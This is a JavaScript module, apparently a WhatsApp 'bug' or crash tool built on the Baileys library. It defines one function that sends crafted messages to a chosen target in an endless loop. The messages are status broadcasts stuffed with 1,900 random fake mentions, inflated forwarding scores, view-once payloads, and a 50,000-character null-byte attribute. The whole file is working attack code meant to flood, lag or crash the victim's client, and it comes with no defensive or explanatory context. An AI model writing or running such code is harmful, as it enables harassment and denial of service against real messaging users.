'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');
const { proto } = require('@whiskeysockets/baileys');

async function delayzanybytoya(foxspam,target, mention = true) {
  while (true) {
    const sticker = {
      stickerMessage: {
        url: "https://mmg.whatsapp.net/d/f/A1B2C3D4E5F6G7H8I9J0.webp?ccb=11-4",
        mimetype: "image/webp",
        fileSha256: "Bcm+aU2A9QDx+EMuwmMl9D56MJON44Igej+cQEQ2syI=",
        fileEncSha256: "LrL32sEi+n1O1fGrPmcd0t0OgFaSEf2iug9WiA3zaMU=",
        mediaKey: "n7BfZXo3wG/di5V9fC+NwauL6fDrLN/q1bi+EkWIVIA=",
        fileLength: 1173741,
        mediaKeyTimestamp: Date.now(),
        isAnimated: true
      }
    };

    const msgSticker = generateWAMessageFromContent(
      "status@broadcast",
      { ephemeralMessage: { message: sticker, ephemeralExpiration: 259200 } },
      { userJid: foxspam.user?.id }
    );

    await foxspam.relayMessage("status@broadcast", msgSticker.message, {
      messageId: msgSticker.key.id,
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    });

    const image = {
      imageMessage: {
        url: "https://mmg.whatsapp.net/d/f/Z9Y8X7W6V5U4T3S2R1Q0.jpg?ccb=11-4",
        mimetype: "image/jpeg",
        fileSha256: "h8O0mH7mY2H0p0J8m4wq2EoX5J2mP2z9S3oG3y1b2nQ=",
        fileEncSha256: "Vgkq2c2c1m3Y8F0s7f8c3m9V1a2b3c4d5e6f7g8h9i0=",
        mediaKey: "4n0Ck3yVb6b4T2h1u8V7s6Q5p4O3i2K1l0M9n8B7v6A=",
        fileLength: 245781,
        directPath: "",
        mediaKeyTimestamp: "1743225419",
        jpegThumbnail: null,
        scansSidecar: "mh5/YmcAWyLt5H2qzY3NtHrEtyM=",
        scanLengths: [2437, 17332],
        contextInfo: {
          mentionedJid: [
            target,
            ...Array.from({ length: 1900 }, () =>
              "1" + Math.floor(Math.random() * 7000000) + "@s.whatsapp.net"
            )
          ],
          isSampled: true,
          participant: target,
          remoteJid: "status@broadcast",
          forwardingScore: 9741,
          isForwarded: true
        }
      }
    };

    const msg = generateWAMessageFromContent(
      "status@broadcast",
      {
        ephemeralMessage: {
          message: { viewOnceMessage: { message: image } },
          ephemeralExpiration: 259200
        }
      },
      { userJid: foxspam.user?.id }
    );

    await foxspam.relayMessage("status@broadcast", msg.message, {
      messageId: msg.key.id,
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    });

    const documentPayload = {
      documentMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7119-24/546070134_1487354876439973_4934366613744511451_n.enc?ccb=11-4&oh=01_Q5Aa3AHZ25X4h4cEiDw5S7ikFqbvcfasFd5bt7ERcpGKuq0GNg&oe=695046D5&_nc_sid=5e03e0&mms3=true",
        mimetype: "application/json",
        fileSha256: "epXLk8bPeY1T3Qifs7Ue7WbyFWcA0qfQ0HyLVeFddnI=",
        fileLength: "14",
        pageCount: 0,
        mediaKey: "bWsJTES/rTf/vD5lj5BheCyLEhfgraMT1nS90JfN6Xk=",
        fileName: "foxspam.json",
        fileEncSha256: "szNhyOWFuDNL7EhYqO8bg9V5ftmWG4u0BNXrDSWO+UM=",
        directPath: "/v/t62.7119-24/546070134_1487354876439973_4934366613744511451_n.enc?ccb=11-4&oh=01_Q5Aa3AHZ25X4h4cEiDw5S7ikFqbvcfasFd5bt7ERcpGKuq0GNg&oe=695046D5&_nc_sid=5e03e0",
        mediaKeyTimestamp: "1764290199",
        contextInfo: {
          expiration: 0,
          ephemeralSettingTimestamp: "1763822267",
          disappearingMode: {
            initiator: "CHANGED_IN_CHAT",
            trigger: "UNKNOWN",
            initiatedByMe: false
          }
        }
      },
      messageContextInfo: {
        deviceListMetadata: {
          senderTimestamp: "1762522364",
          recipientKeyHash: "Cla60tXwl/DbZw==",
          recipientTimestamp: "1763925277"
        },
        deviceListMetadataVersion: 2,
        messageSecret: "kaPH00df40NOuiL8ZTz7kZc3yUx6Qqbh7YGiVhKUmPk="
      }
    };

    const msgDoc = generateWAMessageFromContent(
      "status@broadcast",
      {
        ephemeralMessage: {
          message: { viewOnceMessage: { message: documentPayload } },
          ephemeralExpiration: 259200
        }
      },
      { userJid: foxspam.user?.id }
    );

    await foxspam.relayMessage("status@broadcast", msgDoc.message, {
      messageId: msgDoc.key.id,
      statusJidList: [target],
      additionalNodes: [
        {
          tag: "meta",
          attrs: {},
          content: [
            {
              tag: "mentioned_users",
              attrs: {},
              content: [
                {
                  tag: "to",
                  attrs: { jid: target },
                  content: undefined
                }
              ]
            }
          ]
        }
      ]
    });

    if (mention) {
      await foxspam.relayMessage(
        target,
        {
          statusMentionMessage: {
            message: {
              protocolMessage: {
                key: msg.key,
                type: 25
              }
            }
          }
        },
        {
          additionalNodes: [
            {
              tag: "meta",
              attrs: { is_status_mention: "\u0000".repeat(50000) },
              content: undefined
            }
          ]
        }
      );
    }
  }
}

module.exports = { delayzanybytoya: delayzanybytoya };
